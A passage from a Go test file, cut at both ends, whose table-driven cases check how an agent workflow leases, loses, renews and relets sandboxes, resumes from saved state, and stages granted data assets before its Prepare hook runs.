			wantResume: func(t *testing.T, r *operantv1.Resume) {
				if got := r.GetAgent().GetSession(); len(got) != 0 {
					t.Errorf("resume carries session %v", got)
				}
			},
		},
		{
			name:       "success - a run resumed working without a lease relets again at once when denied, until it first sleeps",
			resume:     working(false),
			deniedAt:   1,
			replies:    []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "read"}`))},
			wantSaid:   map[int][]string{0: {"This is a new sandbox", slept("sandbox lease denied: denied")}},
			wantRelets: 2,
			wantResult: &operantv1.Result{Quit: "read"},
		},
		{
			name:         "success - a one-shot run resumed working without a lease relets again at once when denied, and completes",
			edit:         afterQuit,
			resume:       working(true),
			deniedAt:     1,
			replies:      []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "read"}`))},
			wantRelets:   2,
			wantResult:   &operantv1.Result{Quit: "read"},
			wantSteps:    []string{"release sb-1", `after "read" on sb-2 at 0s`, "release sb-2"},
			wantComplete: true,
		},
		{
			name:        "error - a run resumed in a phase but Working or Asleep fails, as none continues as new while Concluding",
			resume:      &operantv1.Resume{Phase: operantv1.Phase_PHASE_CONCLUDING},
			wantErrType: "BadResume",
		},
		{
			name: "success - a relet names the toolsets the definition offers by then",
			edit: func(op *testOperant) {
				op.Agent.Tools = []agent.Toolset{agent.Command, agent.Filesystem}
				tools := op.Agent.Tools
				op.Prepare = func(workflow.Context, *agentv1.Task, *sandboxv1.Handle) error {
					tools[1] = agent.Toolset{Name: "count"}
					return nil
				}
			},
			replies:      []*agentv1.CallModelOutput{reply("", call("q1", "quit", `{"reason": "first"}`)), reply("", call("q2", "quit", `{"reason": "second"}`))},
			after:        time.Hour,
			wantRelets:   1,
			wantToolsets: [][]string{{"command", "filesystem"}, {"command", "count"}},
			wantResult:   &operantv1.Result{Quit: "second"},
		},
		{
			name:           "success - a run started before toolsets names none, in a relet too",
			beforeToolsets: true,
			replies:        []*agentv1.CallModelOutput{reply("", call("q1", "quit", `{"reason": "first"}`)), reply("", call("q2", "quit", `{"reason": "second"}`))},
			after:          time.Hour,
			wantRelets:     1,
			wantToolsets:   [][]string{nil, nil},
			wantResult:     &operantv1.Result{Quit: "second"},
		},
		{
			name: "success - Prepare runs once, after the grant, on the leased sandbox's handle",
			edit: func(op *testOperant) {
				op.Prepare = func(ctx workflow.Context, charter *agentv1.Task, sandbox *sandboxv1.Handle) error {
					if !proto.Equal(sandbox, &sandboxv1.Handle{SandboxId: "sb-1", TaskQueue: "sandbox-sb-1"}) {
						return fmt.Errorf("prepared on %v", sandbox)
					}
					_, err := handle.Run(ctx, sandbox, "echo "+charter.GetScope(), time.Minute)
					return err
				}
			},
			toolsMock: func(_ *testsuite.TestWorkflowEnvironment, commands *sandboxmocks.MockCommandsActivities) {
				commands.EXPECT().Run(mock.Anything, equals(&sandboxv1.RunInput{Args: &sandboxv1.RunArgs{Command: "echo fix #7"}})).
					Return(&sandboxv1.RunResult{Process: "p1"}, nil).Once()
			},
			replies:    []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "cloned"}`))},
			wantResult: &operantv1.Result{Quit: "cloned"},
		},
		{
			name: "success - a resumed run recorded before its provider requests no sandbox, renews its lease at once, and reads its inbox",
			resume: &operantv1.Resume{
				Agent: &agentv1.State{Model: "claude-test", Tools: definition().Agent.Offered(), Context: &agentv1.Context{Messages: []*agentv1.Message{{Role: "system", Content: "You are an author."}}}},
				Inbox: []string{"Message from alice:\nresumed"}, //nolint:staticcheck // as recorded histories start
				Lease: &sandboxv1.Lease{SandboxId: "sb-1", TaskQueue: "sandbox-sb-1", Expiry: timestamppb.New(start.Add(time.Minute)), RenewBefore: durationpb.New(5 * time.Minute)},
			},
			replies:           []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "read"}`))},
			wantSaid:          map[int][]string{0: {"Message from alice:\nresumed"}},
			wantResult:        &operantv1.Result{Quit: "read"},
			wantLeaseRequests: 1,
		},
		{
			name:     "success - continues as new after 50 turns without a stop, carrying the Agent, its lease and a pending message",
			replies:  bound,
			during:   map[int]string{turnsPerRun - 1: "pending"},
			wantKept: true,
			wantResume: func(t *testing.T, r *operantv1.Resume) {
				if want := []*operantv1.Entry{feedbackEntry(reminder), message("pending")}; r.GetPhase() != operantv1.Phase_PHASE_WORKING || !slices.EqualFunc(r.GetEntries(), want, sameEntry) {
					t.Errorf("resume carries phase %v and entries %v", r.GetPhase(), r.GetEntries())
				}
				// The system prompt, the brief, and each reply but the last with its reminder.
				if got := len(conversation(r.GetAgent()).GetMessages()); got != 1+2*turnsPerRun {
					t.Errorf("resume carries %d messages, want %d", got, 1+2*turnsPerRun)
				}
				// The transcript holds the conversation, and the context only what it does not yet: nothing, after a reply.
				a := r.GetAgent()
				if got, want := int(a.GetTranscript().GetLength()), 1+2*turnsPerRun; got != want {
					t.Errorf("the transcript holds %d messages, want %d", got, want)
				}
				if got := len(a.GetContext().GetMessages()); got != 0 {
					t.Errorf("Resume.agent.context holds %d messages, want only the increment, none", got)
				}
			},
		},
		{
			name:     "success - a one-shot run continues as new at the turn bound, carrying OneShot",
			edit:     oneShot,
			replies:  bound,
			wantKept: true,
			wantResume: func(t *testing.T, r *operantv1.Resume) {
				if !r.GetOneShot() {
					t.Error("resume drops OneShot")
				}
			},
		},
		{
			name:        "error - a Charter that does not decode fails before any sandbox",
			charter:     `{"scope": "fix #7", "nope": 1}`,
			wantErrType: "BadCharter",
		},
		{
			name:        "error - a Charter its template rejects fails before any sandbox",
			edit:        func(op *testOperant) { op.Agent.Prompt.Charter = `{{index "x" (len .Scope)}}` },
			wantErrType: "BadCharter",
		},
		{
			name:        "error - no sandbox assigned in time",
			assign:      "none",
			wantErrType: "SandboxLeaseTimeout",
		},
		{
			name:        "error - a relet with no sandbox assigned in time ends the run, its late assignment taken by none",
			replies:     []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "first"}`))},
			after:       time.Hour,
			assignAfter: map[int]time.Duration{2: leaseWait + time.Minute},
			wantRelets:  1,
			wantErrType: "SandboxLeaseTimeout",
		},
		{
			name:        "error - a relet denied as not sealed ends the run with its cause",
			replies:     []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "first"}`))},
			after:       time.Hour,
			deniedAt:    2,
			deniedCause: sandboxv1.DenyCause_DENY_CAUSE_NOT_SEALED,
			wantRelets:  1,
			wantErrType: LeaseDeniedType,
			wantDenied:  LeaseDenied{Cause: sandboxv1.DenyCause_DENY_CAUSE_NOT_SEALED},
		},
		{
			name:        "error - a run before relet-sleeps-on-failure fails on a deny naming its released sandbox",
			beforeRelet: true,
			replies:     []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "first"}`))},
			after:       time.Hour,
			staleDenyAt: 2,
			grantAfter:  map[int]time.Duration{2: time.Minute},
			wantRelets:  1,
			wantErrType: LeaseDeniedType,
			wantDenied:  LeaseDenied{Cause: sandboxv1.DenyCause_DENY_CAUSE_SANDBOX_CLOSED},
		},
		{
			name:        "error - a run before relet-sleeps-on-failure fails on a relet denied",
			beforeRelet: true,
			replies:     []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "first"}`))},
			after:       time.Hour,
			deniedAt:    2,
			wantRelets:  1,
			wantErrType: LeaseDeniedType,
			wantDenied:  LeaseDenied{Cause: sandboxv1.DenyCause_DENY_CAUSE_LEASED},
		},
		{
			name:         "error - a lease never granted fails the Operant, which releases the assigned sandbox",
			unansweredAt: 1,
			wantErrType:  "SandboxLeaseTimeout",
		},
		{
			name:         "error - a run before hear-lease-lost fails on a renewal unanswered, and releases",
			edit:         preparesFor(20 * time.Minute),
			beforeLoss:   true,
			leaseFor:     15 * time.Minute,
			unansweredAt: 2,
			wantErrType:  "SandboxLeaseTimeout",
		},
		{
			name:         "success - a renewal unanswered loses the lease, and the run sleeps until a Message relets",
			edit:         preparesFor(20 * time.Minute),
			leaseFor:     15 * time.Minute,
			unansweredAt: 2,
			after:        time.Hour,
			replies:      []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "second"}`))},
			wantSaid:     map[int][]string{0: {cutShort + "sandbox lease timed out: no answer to the lease request", "Message from alice:\nonce more"}},
			wantRelets:   1,
			wantLost:     1,
			wantResult:   &operantv1.Result{Quit: "second"},
		},
		{
			name:        "success - a deny answering a renewal loses the lease, and the run sleeps until a Message relets",
			edit:        preparesFor(20 * time.Minute),
			leaseFor:    15 * time.Minute,
			deniedAt:    2,
			deniedCause: sandboxv1.DenyCause_DENY_CAUSE_SANDBOX_CLOSED,
			after:       time.Hour,
			replies:     []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "second"}`))},
			wantSaid:    map[int][]string{0: {cutShort + "sandbox lease denied: denied", "Message from alice:\nonce more"}},
			wantRelets:  1,
			wantLost:    1,
			wantResult:  &operantv1.Result{Quit: "second"},
		},
		{
			name:    "success - a lease lost during a gate drops the finish, which the Agent makes again on the next sandbox",
			replies: []*agentv1.CallModelOutput{reply("", finish("first")), reply("", finish("again"))},
			toolsMock: func(env *testsuite.TestWorkflowEnvironment, commands *sandboxmocks.MockCommandsActivities) {
				commands.EXPECT().Run(mock.Anything, mock.MatchedBy(func(in *sandboxv1.RunInput) bool { return in.GetArgs().GetCommand() == "make test" })).
					Run(func(context.Context, *sandboxv1.RunInput) {
						env.SignalWorkflow(sandboxv1.SandboxLeaseDenySignalName, &sandboxv1.SandboxLeaseDenyInput{
							SandboxId: "sb-1", Cause: sandboxv1.DenyCause_DENY_CAUSE_SANDBOX_CLOSED, Reason: "sandbox closed",
						})
					}).
					Return(&sandboxv1.RunResult{Process: "make test", State: &execdv1.State{Status: execdv1.Status_STATUS_EXITED}}, nil).Once()
				// The loss can cancel the first make lint before it starts.
				commands.EXPECT().Run(mock.Anything, mock.MatchedBy(func(in *sandboxv1.RunInput) bool { return in.GetArgs().GetCommand() == "make lint" })).
					Return(&sandboxv1.RunResult{Process: "make lint", State: &execdv1.State{Status: execdv1.Status_STATUS_EXITED}}, nil).Maybe()
			},
			gateExits:  map[string][]int32{"make test": {0}},
			after:      time.Hour,
			wantSaid:   map[int][]string{1: {fmt.Sprintf(stopLost, "finish") + "sandbox lease denied: sandbox closed", "Message from alice:\nonce more"}},
			wantRelets: 1,
			wantLost:   1,
			wantResult: finished("again"),
		},
		{
			name:       "success - a lease lost during Prepare cancels it, and the run sleeps on the deny until a Message relets",
			edit:       preparesFor(2 * time.Hour),
			closedAt:   time.Hour,
			closed:     "sb-1",
			after:      3 * time.Hour,
			replies:    []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "second"}`))},
			wantSaid:   map[int][]string{0: {"This is a new sandbox", cutShort + "sandbox lease denied: sandbox closed", "Message from alice:\nonce more"}},
			wantRelets: 1,
			wantLost:   1,
			wantResult: &operantv1.Result{Quit: "second"},
		},
		{
			name: "success - a lease lost during a tool call answers the calls left as interrupted, and the next Message relets",
			replies: []*agentv1.CallModelOutput{
				reply("", call("c1", "run", `{"command": "make build"}`), call("c2", "run", `{"command": "make test"}`)),
				reply("", call("q", "quit", `{"reason": "second"}`)),
			},
			toolsMock: func(env *testsuite.TestWorkflowEnvironment, commands *sandboxmocks.MockCommandsActivities) {
				commands.EXPECT().Run(mock.Anything, equals(&sandboxv1.RunInput{Args: &sandboxv1.RunArgs{Command: "make build"}})).
					Run(func(context.Context, *sandboxv1.RunInput) {
						env.SignalWorkflow(sandboxv1.SandboxLeaseDenySignalName, &sandboxv1.SandboxLeaseDenyInput{
							SandboxId: "sb-1", Cause: sandboxv1.DenyCause_DENY_CAUSE_SANDBOX_CLOSED, Reason: "sandbox closed",
						})
					}).
					Return(&sandboxv1.RunResult{Process: "p1"}, nil).Once()
			},
			after:      time.Hour,
			wantSaid:   map[int][]string{1: {"not run: the sandbox closed", "This is a new sandbox", cutShort + "sandbox lease denied: sandbox closed", "Message from alice:\nonce more"}},
			wantWakes:  []string{"lost"},
			wantRelets: 1,
			wantLost:   1,
			wantResult: &operantv1.Result{Quit: "second"},
		},
		{
			name: "success - a one-shot Operant that loses its lease relets at once, and completes on the new sandbox",
			edit: afterQuit,
			replies: []*agentv1.CallModelOutput{
				reply("", call("c1", "run", `{"command": "make build"}`)),
				reply("", call("q", "quit", `{"reason": "second"}`)),
			},
			toolsMock:    closesOnBuild(1),
			wantSaid:     map[int][]string{1: {"not run: the sandbox closed", "This is a new sandbox", cutShort + "sandbox lease denied: sandbox closed"}},
			wantWakes:    []string{"lost"},
			wantRelets:   1,
			wantLost:     1,
			wantResult:   &operantv1.Result{Quit: "second"},
			wantSteps:    []string{`after "second" on sb-2 at 0s`, "release sb-2"},
			wantComplete: true,
		},
		{
			name: "success - a one-shot Operant's relets count only those since its Agent last finished a turn",
			edit: afterQuit,
			replies: []*agentv1.CallModelOutput{
				reply("", call("c1", "run", `{"command": "make build"}`)), reply("thinking"),
				reply("", call("c2", "run", `{"command": "make build"}`)), reply("thinking"),
				reply("", call("c3", "run", `{"command": "make build"}`)), reply("thinking"),
				reply("", call("c4", "run", `{"command": "make build"}`)), reply("thinking"),
				reply("", call("q", "quit", `{"reason": "done"}`)),
			},
			toolsMock:    closesOnBuild(4),
			wantRelets:   4,
			wantLost:     4,
			wantResult:   &operantv1.Result{Quit: "done"},
			wantSteps:    []string{`after "done" on sb-5 at 0s`, "release sb-5"},
			wantComplete: true,
		},
		{
			name: "success - a one-shot Operant whose relets run out quits naming the lost sandbox, and completes though After fails with no sandbox",
			edit: func(op *testOperant) {
				op.OneShot = true
				op.After = func(ctx workflow.Context, _ *agentv1.Task, result *Result[*agentv1.Instructions], sandbox *sandboxv1.Handle) error {
					_, err := handle.Get(ctx, sandbox, "/work/notes.md")
					steps = append(steps, fmt.Sprintf("after %q at %v: %v", result.Quit, workflow.Now(ctx).Sub(start), err != nil))
					return err
				}
			},
			replies: []*agentv1.CallModelOutput{reply("", call("c1", "run", `{"command": "make build"}`))},
			toolsMock: func(env *testsuite.TestWorkflowEnvironment, commands *sandboxmocks.MockCommandsActivities) {
				closesOnBuild(1)(env, commands)
				sandboxv1.RegisterGetFileActivity(env, func(ctx context.Context, _ *sandboxv1.GetFileInput) (*sandboxv1.GetFileResult, error) {
					return nil, temporal.NewNonRetryableApplicationError("no sandbox serves "+activity.GetInfo(ctx).TaskQueue, "NoSandbox", nil)
				})
			},
			deniedFrom:   2,
			wantRelets:   3,
			wantLost:     1,
			wantResult:   &operantv1.Result{Quit: fmt.Sprintf(gaveUp, "sb-1", maxRelets)},
			wantWakes:    []string{"lost"},
			wantSteps:    []string{"release sb-2", "release sb-3", "release sb-4", fmt.Sprintf("after %q at 3m0s: true", fmt.Sprintf(gaveUp, "sb-1", maxRelets))},
			wantComplete: true,
		},
		{
			name:      "success - an Operant not one-shot that loses its lease leases no new sandbox without a Message, and continues as new after a day asleep",
			replies:   []*agentv1.CallModelOutput{reply("", call("c1", "run", `{"command": "make build"}`))},
			toolsMock: closesOnBuild(1),
			wantLost:  1,
		},
		{
			name: "success - a lease lost by a holder resumed asleep is dropped, and the next Message relets",
			resume: &operantv1.Resume{
				Agent: &agentv1.State{Provider: "test", Model: "claude-test", Tools: definition().Agent.Offered(),
					Context: &agentv1.Context{Messages: []*agentv1.Message{{Role: "system", Content: "You are an author."}}}},
				Lease:  &sandboxv1.Lease{SandboxId: "sb-0", TaskQueue: "sandbox-sb-0", Expiry: timestamppb.New(start.Add(25 * time.Hour)), RenewBefore: durationpb.New(5 * time.Minute)},
				Result: &operantv1.Result{Quit: "first"},
			},
			closedAt:   time.Hour,
			closed:     "sb-0",
			after:      2 * time.Hour,
			replies:    []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "second"}`))},
			wantSaid:   map[int][]string{0: {"This is a new sandbox", "Message from alice:\nonce more"}},
			wantRelets: 1,
			wantResult: &operantv1.Result{Quit: "second"},
		},
		{
			name:       "success - a deny naming another sandbox mid-run answers nothing",
			edit:       preparesFor(2 * time.Hour),
			closedAt:   time.Hour,
			closed:     "sb-9",
			replies:    []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "blocked"}`))},
			wantResult: &operantv1.Result{Quit: "blocked"},
		},
		{
			name:       "success - a run before hear-lease-lost reads no deny between renewals",
			edit:       preparesFor(2 * time.Hour),
			beforeLoss: true,
			closedAt:   time.Hour,
			closed:     "sb-1",
			replies:    []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "blocked"}`))},
			wantResult: &operantv1.Result{Quit: "blocked"},
		},
		{
			name: "error - a Call's other error fails the Operant, which releases",
			edit: offers(func(workflow.Context, *agent.Session, *emptypb.Empty) (*agentv1.ToolOutput, error) {
				return nil, temporal.NewApplicationError("broken", "Broken")
			}),
			replies:     []*agentv1.CallModelOutput{reply("", call("c1", "count", `{}`))},
			wantErrType: "Broken",
		},
		{
			name: "error - After's other error fails the Operant, which releases",
			edit: func(op *testOperant) {
				op.After = func(workflow.Context, *agentv1.Task, *Result[*agentv1.Instructions], *sandboxv1.Handle) error {
					return temporal.NewApplicationError("disk full", "AfterBroke")
				}
			},
			replies:     []*agentv1.CallModelOutput{reply("", finish("done"))},
			gateExits:   map[string][]int32{"make test": {0}, "make lint": {0}},
			wantErrType: "AfterBroke",
		},
		{
			name: "error - a cancelled Operant releases its lease",
			edit: func(op *testOperant) {
				op.Prepare = func(ctx workflow.Context, _ *agentv1.Task, _ *sandboxv1.Handle) error {
					return workflow.Sleep(ctx, 2*time.Hour)
				}
			},
			cancelAfter: time.Hour,
			wantCancel:  true,
		},
		{
			name:        "error - a released Operant cancelled releases nothing more",
			replies:     []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "blocked"}`))},
			cancelAfter: time.Hour,
			wantResult:  &operantv1.Result{Quit: "blocked"},
			wantCancel:  true,
		},
		{
			name: "success - a first run records its Grants and Place's assets in the brief's SideEffect, so it records as many as a run with no Grants; GetGrant answers them, the Session holds them, and no model call reads any of them",
			edit: placing,
			replies: []*agentv1.CallModelOutput{
				reply("", call("c1", "run", `{"command": "ls"}`)),
				reply("", call("q", "quit", `{"reason": "done"}`)),
			},
			toolsMock: func(_ *testsuite.TestWorkflowEnvironment, commands *sandboxmocks.MockCommandsActivities) {
				commands.EXPECT().Run(mock.Anything, mock.Anything).Return(&sandboxv1.RunResult{Process: "p1", Output: "notes.md"}, nil).Once()
			},
			wantResult:      &operantv1.Result{Quit: "done"},
			wantSideEffects: new(3),
			wantGrant:       papersGrant,
			unheard:         grantMarks,
			wantResume:      func(t *testing.T, r *operantv1.Resume) { wantHeld(t, r, papersGrant) },
		},
		{
			name: "success - a run with no Grants records the SideEffects it did before grant-v1, writes no grant, and GetGrant answers it empty",
			replies: []*agentv1.CallModelOutput{
				reply("", call("c1", "run", `{"command": "ls"}`)),
				reply("", call("q", "quit", `{"reason": "done"}`)),
			},
			toolsMock: func(_ *testsuite.TestWorkflowEnvironment, commands *sandboxmocks.MockCommandsActivities) {
				commands.EXPECT().Run(mock.Anything, mock.Anything).Return(&sandboxv1.RunResult{Process: "p1", Output: "notes.md"}, nil).Once()
			},
			wantResult:      &operantv1.Result{Quit: "done"},
			wantSideEffects: new(3),
			wantBrief:       `{"Text":"Task: fix #7","Err":""}`,
			wantToolsets:    [][]string{{"command"}},
			wantSteps:       []string{"release sb-1"},
			wantGrant:       &operantv1.Grant{},
			wantResume:      func(t *testing.T, r *operantv1.Resume) { wantHeld(t, r, nil) },
		},
		{
			name:            "success - a run records its Close and Idle in the brief's SideEffect beside the grant, and carries them and the idle clock in its Resume",
			edit:            func(op *testOperant) { op.Close, op.Idle = "wrap up", 48*time.Hour },
			replies:         []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "done"}`))},
			wantResult:      &operantv1.Result{Quit: "done"},
			wantSideEffects: new(3),
			wantBrief:       `{"Text":"Task: fix #7","Err":"","Close":"wrap up","Idle":172800000000000}`,
			wantResume: func(t *testing.T, r *operantv1.Resume) {
				if r.GetClose() != "wrap up" || r.GetIdle().AsDuration() != 48*time.Hour || r.GetAsleepSince() == nil {
					t.Errorf("Resume holds Close %q, Idle %v and clock %v", r.GetClose(), r.GetIdle(), r.GetAsleepSince())
				}
			},
		},
		{
			name: "success - Grants without Place record the sets alone",
			edit: providing(granting([]grant.Set{papers}), fake{}),
			replies: []*agentv1.CallModelOutput{
				reply("", call("q", "quit", `{"reason": "done"}`)),
			},
			wantResult: &operantv1.Result{Quit: "done"},
			wantGrant:  &operantv1.Grant{Sets: papersGrant.GetSets()},
		},
		{
			name: "success - a guard reads the grant through Scope.Load; grant.Of answers its Access in Prepare, a Check and After, and nil in a Tool's Call",
			edit: func(op *testOperant) {
				placing(op)
				of := func(step string, ctx workflow.Context) {
					steps = append(steps, fmt.Sprintf("%s %d", step, len(grant.Of(ctx))))
				}
				op.Prepare = func(ctx workflow.Context, _ *agentv1.Task, _ *sandboxv1.Handle) error {
					of("prepare", ctx)
					return nil
				}
				offers(func(ctx workflow.Context, _ *agent.Session, _ *emptypb.Empty) (*agentv1.ToolOutput, error) {
					of("call", ctx)
					return &agentv1.ToolOutput{Output: "counted"}, nil
				})(op)
				op.Agent.Policy = []agent.Rule{agent.Guard("count", func(s agent.Scope, _ *emptypb.Empty) error {
					held := &operantv1.Grant{}
					if s.Load(GrantKey, held) {
						steps = append(steps, "guard "+held.GetSets()[0].GetName())
					}
					return nil
				})}
				op.Conclude = []testStage{{Gates: []testGate{Check("granted", func(ctx workflow.Context, _ *testRound) error {
					of("check", ctx)
					return nil
				})}}}
				op.After = func(ctx workflow.Context, _ *agentv1.Task, _ *Result[*agentv1.Instructions], _ *sandboxv1.Handle) error {
					of("after", ctx)
					return nil
				}
			},
			replies: []*agentv1.CallModelOutput{
				reply("", call("c1", "count", `{}`)),
				reply("", finish("done")),
			},
			wantResult: finished("done"),
			wantGrant:  papersGrant,
			wantSteps:  []string{admitPapers, "stage " + paperPath + " on sb-1 reading " + papersScope, "prepare 2", "guard " + papersName, "call 0", "check 2", "after 2", "release sb-1"},
		},
		{
			name: "success - a Place that edits its Charter edits a copy: Prepare reads the run's own",
			edit: func(op *testOperant) {
				placing(op)
				op.Place = func(charter *agentv1.Task) []data.Asset {
					charter.Scope = "edited"
					return []data.Asset{paper}
				}
				op.Prepare = func(_ workflow.Context, charter *agentv1.Task, _ *sandboxv1.Handle) error {
					steps = append(steps, "prepare "+charter.GetScope())
					return nil
				}
			},
			replies:    []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "done"}`))},
			wantResult: &operantv1.Result{Quit: "done"},
			wantGrant:  papersGrant,
			wantSteps:  []string{admitPapers, "stage " + paperPath + " on sb-1 reading " + papersScope, "prepare fix #7", "release sb-1"},
		},
		{
			name: "success - the grant survives a release and a relet on a new sandbox, unchanged",
			edit: placing,
			replies: []*agentv1.CallModelOutput{
				reply("", call("q1", "quit", `{"reason": "first"}`)),
				reply("", call("q2", "quit", `{"reason": "second"}`)),
			},
			after:      time.Hour,
			wantResult: &operantv1.Result{Quit: "second"},
			wantRelets: 1,
			wantGrant:  papersGrant,
			unheard:    grantMarks,
			wantResume: func(t *testing.T, r *operantv1.Resume) { wantHeld(t, r, papersGrant) },
		},
		{
			name: "success - a run resumed holding a grant answers it and carries it on, though the running definition has no Grants",
			edit: dataKinds(data.Kind{Name: papersKind, Needs: needs, Provider: fake{}}),
			resume: func() *operantv1.Resume {
				r := resumed(agent.Command)
				r.Agent.Session = maps.Clone(left)
				r.Agent.Session[GrantKey] = wrapped(papersGrant)
				return r
			}(),
			replies:           []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "done"}`))},
			wantResult:        &operantv1.Result{Quit: "done"},
			wantLeaseRequests: 1,
			wantGrant:         papersGrant,
			wantResume:        func(t *testing.T, r *operantv1.Resume) { wantHeld(t, r, papersGrant) },
		},
		{
			name:              "success - a run resumed holding no grant holds none, though the running definition has Grants",
			edit:              placing,
			resume:            resumed(agent.Command),
			replies:           []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "done"}`))},
			wantResult:        &operantv1.Result{Quit: "done"},
			wantLeaseRequests: 1,
			wantGrant:         &operantv1.Grant{},
			wantResume:        func(t *testing.T, r *operantv1.Resume) { wantHeld(t, r, nil) },
		},
		{
			name:        "success - a run started before grant-v1 resolves no Grants",
			edit:        placing,
			beforeGrant: true,
			replies:     []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "done"}`))},
			wantResult:  &operantv1.Result{Quit: "done"},
			wantGrant:   &operantv1.Grant{},
			wantResume:  func(t *testing.T, r *operantv1.Resume) { wantHeld(t, r, nil) },
		},
		{
			name:          "success - a run started before deliver-v1 stages, admits and offers nothing, and asks for no more toolsets",
			edit:          func(op *testOperant) { delivering(op); stepsPrepare(op) },
			beforeDeliver: true,
			replies:       []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "done"}`))},
			wantResult:    &operantv1.Result{Quit: "done"},
			wantToolsets:  [][]string{{"command"}},
			wantOffered:   []string{"run", "output", "send", "stop", "processes", "skill", "finish", "quit"},
			wantSteps:     []string{"prepare sb-1", "release sb-1"},
		},
		{
			name:         "success - a run that delivers admits each kind once, before its Request, which names the provider's toolset and Needs; it stages each asset in order on its sandbox before Prepare, each Stage reading its own set's Placed Access, and offers the provider's tool, over the OnRequest Access alone, which the Agent calls; no model call reads any mark",
			edit:         func(op *testOperant) { delivering(op); stepsPrepare(op) },
			stepRequests: true,
			replies: []*agentv1.CallModelOutput{
				reply("", call("c1", "lookup", `{}`)),
				reply("", call("q", "quit", `{"reason": "done"}`)),
			},
			wantResult:      &operantv1.Result{Quit: "done"},
			wantSideEffects: new(3),
			wantToolsets:    [][]string{{"command", "lookup", needs}},
			wantOffered:     []string{"run", "output", "send", "stop", "processes", "lookup", "skill", "finish", "quit"},
			wantToolsRead:   asking.Access,
			wantAdmits:      1,
			wantSaid:        map[int][]string{1: {"found"}},
			wantSteps: []string{
				"admit " + strings.Join([]string{papersScope, schemaScope, askScope}, ","), "request sb-1", "lease sb-1",
				stagedOn("sb-1", paperPath, papersScope), stagedOn("sb-1", schemaPath, schemaScope), "prepare sb-1", "release sb-1",
			},
			unheard: grantMarks,
		},
		{
			name: "success - a warm wake stages nothing, its files standing",
			warm: true,
			edit: func(op *testOperant) { placing(op); stepsPrepare(op) },
			replies: []*agentv1.CallModelOutput{
				reply("", call("q1", "quit", `{"reason": "first"}`)),
				reply("", call("q2", "quit", `{"reason": "second"}`)),
			},
			after:         time.Hour,
			wantWakes:     []string{"warm"},
			extraReleases: 1,
			wantResult:    &operantv1.Result{Quit: "second"},
			wantSteps:     []string{admitPapers, stagedOn("sb-1", paperPath, papersScope), "prepare sb-1", "release sb-1", "release sb-1"},
		},
		{
			name: "success - a warm wake with PrepareWarm reruns Prepare alone, staging nothing",
			warm: true,
			edit: func(op *testOperant) { placing(op); stepsPrepare(op); op.PrepareWarm = true },
			replies: []*agentv1.CallModelOutput{
				reply("", call("q1", "quit", `{"reason": "first"}`)),
				reply("", call("q2", "quit", `{"reason": "second"}`)),
			},
			after:         time.Hour,
			wantWakes:     []string{"warm"},
			extraReleases: 1,
			wantResult:    &operantv1.Result{Quit: "second"},
			wantSteps:     []string{admitPapers, stagedOn("sb-1", paperPath, papersScope), "prepare sb-1", "release sb-1", "prepare sb-1", "release sb-1"},
		},
		{
			name: "success - a lost lease's relet stages the new sandbox again, before Prepare",
			edit: func(op *testOperant) { placing(op); stepsPrepare(op) },
			replies: []*agentv1.CallModelOutput{
				reply("", call("c1", "run", `{"command": "make build"}`)),
				reply("", call("q", "quit", `{"reason": "second"}`)),
			},
			toolsMock:  closesOnBuild(1),
			after:      time.Hour,
			wantWakes:  []string{"lost"},
			wantRelets: 1,
			wantLost:   1,
			wantResult: &operantv1.Result{Quit: "second"},
			wantSteps:  []string{admitPapers, stagedOn("sb-1", paperPath, papersScope), "prepare sb-1", stagedOn("sb-2", paperPath, papersScope), "prepare sb-2", "release sb-2"},
		},
		{
			name:         "error - a first sandbox's staging that the provider refuses fails the run, naming the asset by its place and the refusal, with no turn",
			edit:         func(op *testOperant) { placing(op); stepsPrepare(op) },
			fetchFailsAt: 1,
			wantErrType:  StagingFailedType,
			wantErrText:  "asset 1 was not placed: no such object",
			wantSteps:    []string{admitPapers, "release sb-1"},
		},
		{
			name:         "error - a first sandbox's staging that fails retryably fails the run, its message naming the asset alone, its cause the error",
			edit:         func(op *testOperant) { placing(op); stepsPrepare(op) },
			fetchFailsAt: 1,
			fetchErr:     temporal.NewApplicationError("store unreachable", "Unavailable"),
			wantErrType:  StagingFailedType,
			wantErrText:  "asset 1 was not placed",
			wantErrCause: "store unreachable",
			wantSteps:    []string{admitPapers, "release sb-1"},
		},
		{
			name:        "error - a Stage that returns an error once the run is cancelled ends in the cancellation, not StagingFailed",
			edit:        providing(granting([]grant.Set{papers}, paper), fake{hangs: true}),
			cancelAfter: time.Minute,
			wantCancel:  true,
		},
		{
			name: "success - a relet whose staging fails releases its sandbox and sleeps, telling the Agent no mark, and the next Message leases a new sandbox, not the failed one warm",
			warm: true,
			edit: func(op *testOperant) { placing(op); stepsPrepare(op) },
			replies: []*agentv1.CallModelOutput{
				reply("", call("q1", "quit", `{"reason": "first"}`)),
				reply("", call("q2", "quit", `{"reason": "second"}`)),
			},
			after:        time.Hour,
			deniedAt:     2,
			deniedCause:  sandboxv1.DenyCause_DENY_CAUSE_SANDBOX_CLOSED,
			fetchFailsAt: 2,
			again:        2 * time.Hour,
			wantSaid:     map[int][]string{1: {slept("asset 1 was not placed: no such object"), "This is a new sandbox"}},
			notSaid:      "This is the same sandbox",
			wantWakes:    []string{"new"},
			wantRelets:   2,
			wantResult:   &operantv1.Result{Quit: "second"},
			wantSteps: []string{
